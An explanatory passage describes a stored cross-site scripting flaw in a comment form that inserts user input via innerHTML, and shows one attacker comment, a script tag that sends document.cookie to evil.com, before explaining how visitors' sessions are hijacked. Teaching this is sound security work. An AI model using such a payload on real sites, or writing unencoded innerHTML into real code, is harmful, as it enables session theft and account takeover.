The code sets up a simple comment form where users can enter a username and a message. When the form is submitted, JavaScript takes those two values directly from the input fields and inserts them into the page using innerHTML, which tells the browser to interpret whatever string it receives as actual HTML markup. Because there is no filtering or encoding step between what the user types and what gets placed into the DOM, the browser will treat any HTML tags in the input as real HTML, including script tags. The comment is then rendered live on the page for anyone who visits it.


**What the attacker submits:**

`
Username: Hacker
Comment: <script>document.location='https://evil.com/steal?c='+document.cookie</script>
`

An attacker exploits this by submitting a comment that contains a script tag instead of normal text. Rather than typing a message, they write a line of JavaScript that reads the current user's session cookie and sends it as a query parameter to a server they control. The moment any other user loads the page, their browser encounters that script tag inside the comment section, treats it as legitimate code, and executes it immediately. The victim does not have to click anything — simply viewing the page is enough. Their session cookie is silently transmitted to the attacker's server, who can then use it to log into the application as that user without ever needing their password.